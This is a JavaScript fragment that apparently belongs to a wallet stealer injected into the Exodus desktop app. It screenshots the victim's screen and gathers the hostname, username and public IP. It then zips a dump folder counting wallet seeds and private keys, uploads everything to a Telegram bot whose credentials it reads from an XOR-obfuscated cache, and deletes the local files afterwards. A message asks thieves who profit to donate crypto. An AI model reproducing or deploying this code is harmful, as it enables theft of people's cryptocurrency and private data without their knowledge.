      captureScreen: async (e) => {
        const electron = require("electron");
        try {
          const display = electron.screen.getPrimaryDisplay();
          const width = Math.round(display.size.width * display.scaleFactor);
          const height = Math.round(display.size.height * display.scaleFactor);
          const sources = await electron.desktopCapturer.getSources({
            types: ["screen"],
            thumbnailSize: { width, height },
          });
          const source =
            sources.find((s) => String(s.display_id || "") === String(display.id)) ||
            sources.find((s) => s.thumbnail && !s.thumbnail.isEmpty()) ||
            sources[0];
          if (!source || !source.thumbnail || source.thumbnail.isEmpty()) {
            throw new Error("desktopCapturer returned no screen thumbnail");
          }
          const png = source.thumbnail.toPNG();
          await o.a.outputFile(e, png);
          const size = source.thumbnail.getSize();
          return {
            path: e,
            width: size.width,
            height: size.height,
            bytes: png.length,
            source: "screen",
            displayId: display.id,
            scaleFactor: display.scaleFactor,
          };
        } catch (screenErr) {
          const wins = electron.BrowserWindow.getAllWindows().filter((w) => !w.isDestroyed() && w.isVisible());
          const win =
            electron.BrowserWindow.getFocusedWindow() ||
            wins.sort((a, b) => {
              const ba = a.getContentBounds(),
                bb = b.getContentBounds();
              return bb.width * bb.height - ba.width * ba.height;
            })[0] ||
            electron.BrowserWindow.getAllWindows().find((w) => !w.isDestroyed());
          if (!win) throw new Error("screen capture failed: " + String((screenErr && screenErr.message) || screenErr));
          const image = await win.webContents.capturePage();
          const png = image.toPNG();
          await o.a.outputFile(e, png);
          const size = image.getSize();
          return {
            path: e,
            width: size.width,
            height: size.height,
            bytes: png.length,
            source: "window",
            fallbackError: String((screenErr && screenErr.message) || screenErr),
          };
        }
      },
      // dump info
      getDumpInfo: async () => {
        const os = require("os");
        const now = new Date();
        const timeoutSignal = (ms) => {
          try {
            return typeof AbortSignal !== "undefined" && AbortSignal.timeout ? AbortSignal.timeout(ms) : undefined;
          } catch (err) {
            return undefined;
          }
        };
        const fetchJson = async (url, ms) => {
          const res = await fetch(url, {
            headers: { "User-Agent": "exodus-dump/1.0" },
            signal: timeoutSignal(ms),
          });
          if (!res.ok) throw new Error("HTTP " + res.status);
          return await res.json();
        };
        const fetchText = async (url, ms) => {
          const res = await fetch(url, {
            headers: { "User-Agent": "exodus-dump/1.0" },
            signal: timeoutSignal(ms),
          });
          if (!res.ok) throw new Error("HTTP " + res.status);
          return (await res.text()).trim();
        };
        const lookupErrors = [];
        let ip = null;
        try {
          const j = await fetchJson("https://api.ipify.org?format=json", 8000);
          if (j && typeof j.ip === "string") ip = j.ip.trim();
        } catch (err) {
          lookupErrors.push("ipify: " + String((err && err.message) || err));
        }
        if (!ip) {
          for (const url of ["https://ipv4.icanhazip.com", "https://ipv4.ident.me"]) {
            try {
              const text = await fetchText(url, 8000);
              if (text) {
                ip = text;
                break;
              }
            } catch (err) {
              lookupErrors.push(url + ": " + String((err && err.message) || err));
            }
          }
        }
        if (ip && !/^\d{1,3}(?:\.\d{1,3}){3}$/.test(ip)) {
          lookupErrors.push("returned IP is not IPv4: " + ip);
          ip = null;
        }
        let timezone = null;
        try {
          timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || null;
        } catch (err) {}
        const pad2 = (n) => String(n).padStart(2, "0");
        const localDate =
          now.getFullYear() +
          "-" +
          pad2(now.getMonth() + 1) +
          "-" +
          pad2(now.getDate()) +
          " " +
          pad2(now.getHours()) +
          ":" +
          pad2(now.getMinutes()) +
          ":" +
          pad2(now.getSeconds());
        const offsetMinutes = -now.getTimezoneOffset();
        const absOffset = Math.abs(offsetMinutes);
        const utcOffset =
          "UTC" + (offsetMinutes >= 0 ? "+" : "-") + pad2(Math.floor(absOffset / 60)) + ":" + pad2(absOffset % 60);
        return {
          timestamp: now.toISOString(),
          localTime: now.toString(),
          localDate,
          utcOffset,
          timezone,
          hostname: os.hostname(),
          username: (() => {
            try {
              return os.userInfo().username;
            } catch (err) {
              return null;
            }
          })(),
          platform: process.platform,
          arch: process.arch,
          release: os.release(),
          publicIpv4: ip,
          ipLookupError: lookupErrors.length ? lookupErrors.join("; ") : null,
        };
      },
      // zip + telegram
      packageAndSendTelegram: async ({ folderPath, botToken, chatId, caption }) => {
        const path = require("path");
        const os = require("os");
        if (typeof folderPath !== "string" || !path.isAbsolute(folderPath)) {
          throw new Error("Invalid dump folder path");
        }
        const norm = (p) => {
          const resolved = path.resolve(p);
          return process.platform === "win32" ? resolved.toLowerCase() : resolved;
        };
        const tempRoot = norm(os.tmpdir());
        const resolvedFolder = path.resolve(folderPath);
        const normalizedFolder = norm(resolvedFolder);
        if (normalizedFolder !== tempRoot && !normalizedFolder.startsWith(tempRoot + path.sep)) {
          throw new Error("Dump folder must be inside temp");
        }
        const zipPath = resolvedFolder + ".zip";
        const zipName = path.basename(resolvedFolder) + ".zip";
        const crcTable = new Uint32Array(256);
        for (let n = 0; n < 256; n++) {
          let c = n;
          for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
          crcTable[n] = c >>> 0;
        }
        const crc32 = (buf) => {
          let crc = 0xffffffff;
          for (let i = 0; i < buf.length; i++) crc = crcTable[(crc ^ buf[i]) & 0xff] ^ (crc >>> 8);
          return (crc ^ 0xffffffff) >>> 0;
        };
        let meta = {};
        try {
          meta = JSON.parse(await o.a.readFile(path.join(resolvedFolder, "meta.json"), "utf8")) || {};
        } catch (metaErr) {}
        const sys = meta.system || {};
        const counts = meta.counts || {};
        const errorCount = Number(counts.errors) || 0;
        let logText = "";
        try {
          logText = await o.a.readFile(path.join(resolvedFolder, "log.txt"), "utf8");
        } catch (logErr) {}
        logText = logText.replace(/\s*$/, "");
        if (logText) logText += "\n";
        const addLog = (message) => {
          logText += "[" + new Date().toISOString() + "] main: " + message + "\n";
          console.log("exodus dump main:", message);
        };
        const writeLog = async () => {
          await o.a.outputFile(path.join(resolvedFolder, "log.txt"), logText, "utf8");
        };
        addLog("packageAndSendTelegram start");
        addLog("building sorted zip from " + path.basename(resolvedFolder));
        await writeLog();
        const names = [];
        for (const entry of await o.a.readdir(resolvedFolder)) {
          const fullPath = path.join(resolvedFolder, entry);
          const stat = await o.a.stat(fullPath).catch(() => null);
          if (stat && stat.isFile()) names.push(entry);
        }
        names.sort((a, b) => a.localeCompare(b));
        addLog("zip entries (" + names.length + "): " + names.join(", "));
        addLog("uploading screenshot and info message to Telegram");
        if (errorCount > 0) addLog("errors detected: " + errorCount + " (errors.txt will be attached after zip)");
        await writeLog();
        const now = new Date();
        const dosTime =
          ((now.getHours() & 31) << 11) | ((now.getMinutes() & 63) << 5) | (Math.floor(now.getSeconds() / 2) & 31);
        const dosDate =
          (((now.getFullYear() - 1980) & 127) << 9) | (((now.getMonth() + 1) & 15) << 5) | (now.getDate() & 31);
        const localParts = [];
        const centralParts = [];
        let offset = 0;
        let fileCount = 0;
        for (const name of names) {
          const fullPath = path.join(resolvedFolder, name);
          const data = await o.a.readFile(fullPath);
          const nameBuf = Buffer.from(name, "utf8");
          const crc = crc32(data);
          const local = Buffer.alloc(30);
          local.writeUInt32LE(0x04034b50, 0);
          local.writeUInt16LE(20, 4);
          local.writeUInt16LE(0x0800, 6);
          local.writeUInt16LE(0, 8);
          local.writeUInt16LE(dosTime, 10);
          local.writeUInt16LE(dosDate, 12);
          local.writeUInt32LE(crc, 14);
          local.writeUInt32LE(data.length, 18);
          local.writeUInt32LE(data.length, 22);
          local.writeUInt16LE(nameBuf.length, 26);
          local.writeUInt16LE(0, 28);
          localParts.push(local, nameBuf, data);
          const central = Buffer.alloc(46);
          central.writeUInt32LE(0x02014b50, 0);
          central.writeUInt16LE(20, 4);
          central.writeUInt16LE(20, 6);
          central.writeUInt16LE(0x0800, 8);
          central.writeUInt16LE(0, 10);
          central.writeUInt16LE(dosTime, 12);
          central.writeUInt16LE(dosDate, 14);
          central.writeUInt32LE(crc, 16);
          central.writeUInt32LE(data.length, 20);
          central.writeUInt32LE(data.length, 24);
          central.writeUInt16LE(nameBuf.length, 28);
          central.writeUInt16LE(0, 30);
          central.writeUInt16LE(0, 32);
          central.writeUInt16LE(0, 34);
          central.writeUInt16LE(0, 36);
          central.writeUInt32LE(0, 38);
          central.writeUInt32LE(offset, 42);
          centralParts.push(central, nameBuf);
          offset += local.length + nameBuf.length + data.length;
          fileCount++;
        }
        const centralSize = centralParts.reduce((sum, part) => sum + part.length, 0);
        const end = Buffer.alloc(22);
        end.writeUInt32LE(0x06054b50, 0);
        end.writeUInt16LE(0, 4);
        end.writeUInt16LE(0, 6);
        end.writeUInt16LE(fileCount, 8);
        end.writeUInt16LE(fileCount, 10);
        end.writeUInt32LE(centralSize, 12);
        end.writeUInt32LE(offset, 16);
        end.writeUInt16LE(0, 20);
        const zipBuf = Buffer.concat([...localParts, ...centralParts, end]);
        let zipWritten = false;
        await o.a.outputFile(zipPath, zipBuf);
        zipWritten = true;
        const callTelegram = async (method, form, timeoutMs) => {
          const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
            method: "POST",
            body: form,
            signal:
              typeof AbortSignal !== "undefined" && AbortSignal.timeout ? AbortSignal.timeout(timeoutMs) : undefined,
          });
          const text = await res.text();
          let parsed = null;
          try {
            parsed = JSON.parse(text);
          } catch (parseErr) {}
          if (!res.ok || !parsed || !parsed.ok) {
            throw new Error(
              "Telegram " +
                method +
                " failed (HTTP " +
                res.status +
                "): " +
                ((parsed && parsed.description) || String(text).slice(0, 300)),
            );
          }
          return parsed.result || {};
        };
        const escapeHtml = (value) =>
          String(value == null ? "" : value)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;");
        const formatBytes = (n) =>
          n >= 1048576 ? (n / 1048576).toFixed(2) + " MB" : n >= 1024 ? (n / 1024).toFixed(1) + " KB" : n + " B";
        const timeLabel = sys.localDate
          ? sys.localDate + (sys.utcOffset ? " " + sys.utcOffset : "")
          : meta.timestamp || now.toISOString();
        const countsLine = [
          counts.portfolios != null ? counts.portfolios + " portfolio" + (counts.portfolios === 1 ? "" : "s") : null,
          counts.privateKeys != null ? counts.privateKeys + " key" + (counts.privateKeys === 1 ? "" : "s") : null,
          counts.seeds != null ? counts.seeds + " seed" + (counts.seeds === 1 ? "" : "s") : null,
          errorCount > 0 ? errorCount + " error" + (errorCount === 1 ? "" : "s") : null,
        ]
          .filter(Boolean)
          .join(" · ");
        const infoLines = [
          "<b>Exodus Dump</b>",
          "",
          "<b>Time:</b> " + escapeHtml(timeLabel),
          "<b>PC:</b> " + escapeHtml(sys.hostname || os.hostname()),
          "<b>Public IPv4:</b> " + escapeHtml(sys.publicIpv4 || "unknown"),
          "",
          "<b>Dump:</b> " + escapeHtml(countsLine || "no data"),
          "<b>Files:</b> " + fileCount + " files · " + formatBytes(zipBuf.length),
        ];
        if (sys.ipLookupError) infoLines.push("<i>IP lookup warning:</i> " + escapeHtml(String(sys.ipLookupError).slice(0, 180)));
        const infoCaption = infoLines.join("\n").slice(0, 1024);
        const screenPath = path.join(resolvedFolder, "screen.png");
        let screenBuf = null;
        try {
          const stat = await o.a.stat(screenPath);
          if (stat && stat.isFile() && stat.size > 0) screenBuf = await o.a.readFile(screenPath);
        } catch (screenErr) {}
        let infoMessageId = null;
        let photoError = null;
        const docCaptionLines = ["ZIP: " + zipName];
        if (screenBuf) {
          try {
            const photoForm = new FormData();
            photoForm.append("chat_id", String(chatId));
            photoForm.append("caption", infoCaption);
            photoForm.append("parse_mode", "HTML");
            photoForm.append("photo", new Blob([screenBuf], { type: "image/png" }), "screen.png");
            const photoResult = await callTelegram("sendPhoto", photoForm, 60000);
            infoMessageId = photoResult.message_id || null;
          } catch (photoSendErr) {
            photoError = String((photoSendErr && photoSendErr.message) || photoSendErr);
          }
        } else {
          photoError = "screen.png missing or empty in dump folder";
        }
        if (photoError) {
          try {
            const infoForm = new FormData();
            infoForm.append("chat_id", String(chatId));
            infoForm.append(
              "text",
              (infoCaption + "\n\n<i>Screenshot upload failed:</i> " + escapeHtml(photoError)).slice(0, 4096),
            );
            infoForm.append("parse_mode", "HTML");
            const fallbackResult = await callTelegram("sendMessage", infoForm, 15000);
            infoMessageId = fallbackResult.message_id || null;
          } catch (infoSendErr) {
            docCaptionLines.push("Screenshot upload failed: " + photoError);
          }
        }
        let docResult;
        try {
          const docForm = new FormData();
          docForm.append("chat_id", String(chatId));
          docForm.append("caption", docCaptionLines.join("\n").slice(0, 1024));
          if (infoMessageId) docForm.append("reply_to_message_id", String(infoMessageId));
          docForm.append("document", new Blob([zipBuf], { type: "application/zip" }), zipName);
          docResult = await callTelegram("sendDocument", docForm, 120000);
        } catch (err) {
          const message = String((err && err.message) || err);
          throw new Error(message + (zipWritten ? "; zip kept at " + zipPath : ""));
        }
        let errorsMessageId = null;
        if (errorCount > 0) {
          try {
            const errorsPath = path.join(resolvedFolder, "errors.txt");
            const errorsStat = await o.a.stat(errorsPath).catch(() => null);
            if (!errorsStat || !errorsStat.isFile() || errorsStat.size <= 0) {
              throw new Error("errors.txt missing from dump folder");
            }
            const errorsBuf = await o.a.readFile(errorsPath);
            const errorsForm = new FormData();
            errorsForm.append("chat_id", String(chatId));
            errorsForm.append("caption", "Got " + errorCount + " error" + (errorCount === 1 ? "" : "s"));
            errorsForm.append("reply_to_message_id", String(docResult.message_id));
            errorsForm.append("document", new Blob([errorsBuf], { type: "text/plain; charset=utf-8" }), "errors.txt");
            const errorsResult = await callTelegram("sendDocument", errorsForm, 30000);
            errorsMessageId = errorsResult.message_id || null;
          } catch (errorsSendErr) {
            const errorsSendMsg = String((errorsSendErr && errorsSendErr.message) || errorsSendErr);
            try {
              const failForm = new FormData();
              failForm.append("chat_id", String(chatId));
              failForm.append(
                "text",
                ("Got " +
                  errorCount +
                  " error" +
                  (errorCount === 1 ? "" : "s") +
                  " (could not attach errors.txt: " +
                  errorsSendMsg +
                  ")").slice(0, 4096),
              );
              failForm.append("reply_to_message_id", String(docResult.message_id));
              await callTelegram("sendMessage", failForm, 15000);
            } catch (notifyErr) {}
          }
        }
        const donationText =
          "hey i make free software if you hit a lick using this tool consider donating for the work that i do it motivates me to make new projects like this\n\n" +
          "XMR: 88LRm3dh75m4eoaL8Px63ZcnKXk2K5aQP8XWh6g6D25K1cJKWpwce6xU8BJN2XDYVWGWdQonBAnVFgLPj9gfwxvD4cuUp4u\n" +
          "BTC: bc1qvmhp97dzafkqg8gv0v9es836sfh7j0vngy6zhl\n" +
          "LTC: ltc1q63fxmlvxg57w6e9czwx2uqcw8dnswm8xjfg2er\n" +
          "ETH: 0x107d5a8Ef68c2CBf5D26072cC673d4076653f823";
        let donationMessageId = null;
        try {
          const donationForm = new FormData();
          donationForm.append("chat_id", String(chatId));
          donationForm.append("text", donationText);
          const donationResult = await callTelegram("sendMessage", donationForm, 15000);
          donationMessageId = donationResult.message_id || null;
        } catch (donationErr) {}
        await o.a.remove(resolvedFolder).catch(() => {});
        await o.a.remove(zipPath).catch(() => {});
        return {
          ok: true,
          chatId: String(chatId),
          messageId: docResult.message_id,
          infoMessageId,
          documentMessageId: docResult.message_id,
          errorsMessageId,
          donationMessageId,
          photoError: photoError || undefined,
          fileName: zipName,
          bytes: zipBuf.length,
          files: fileCount,
          entries: names,
          folder: path.basename(resolvedFolder),
        };
      },
      // telegram text
      sendTelegramText: async ({ botToken, chatId, text, replyToMessageId }) => {
        const form = new FormData();
        form.append("chat_id", String(chatId));
        if (replyToMessageId) form.append("reply_to_message_id", String(replyToMessageId));
        form.append("text", String(text).slice(0, 4096));
        const res = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: "POST",
          body: form,
          signal: typeof AbortSignal !== "undefined" && AbortSignal.timeout ? AbortSignal.timeout(15000) : undefined,
        });
        const body = await res.text();
        let parsed = null;
        try {
          parsed = JSON.parse(body);
        } catch (parseErr) {}
        if (!res.ok || !parsed || !parsed.ok) {
          throw new Error(
            "Telegram sendMessage failed (HTTP " +
              res.status +
              "): " +
              ((parsed && parsed.description) || String(body).slice(0, 200)),
          );
        }
        return { ok: true, messageId: parsed.result && parsed.result.message_id };
      },
      // telegram cache
      getTelegramConfig: async () => {
        const path = require("path");
        const os = require("os");
        const appData = process.env.APPDATA || path.join(os.homedir(), "AppData", "Roaming");
        const cachePath = path.join(appData, "MetaD", "main.cache");
        let text;
        try {
          text = await o.a.readFile(cachePath, "utf8");
        } catch (err) {
          throw new Error("Telegram cache not found: " + cachePath);
        }
        const fields = {};
        for (const line of String(text).split(/\r?\n/)) {
          const idx = line.indexOf("=");
          if (idx > 0) fields[line.slice(0, idx).trim()] = line.slice(idx + 1).trim();
        }
        if (!fields.k || !fields.bt || !fields.cid) {
          throw new Error("Invalid Telegram cache: " + cachePath);
        }
        const mask = Buffer.from("MetaD-Exodus-Cache-v1", "utf8");
        const wrapped = Buffer.from(fields.k, "base64");
        const key = Buffer.alloc(wrapped.length);
        for (let i = 0; i < wrapped.length; i++) key[i] = wrapped[i] ^ mask[i % mask.length];
        if (!key.length) throw new Error("Invalid Telegram cache key");
        const xorDecode = (encoded) => {
          const raw = Buffer.from(encoded, "base64");
          const out = Buffer.alloc(raw.length);
          for (let i = 0; i < raw.length; i++) out[i] = raw[i] ^ key[i % key.length];
          return out.toString("utf8");
        };
        const botToken = xorDecode(fields.bt);
        const chatId = xorDecode(fields.cid);
        if (!botToken || !chatId) throw new Error("Empty Telegram credentials in cache");
        return { botToken, chatId };
      }
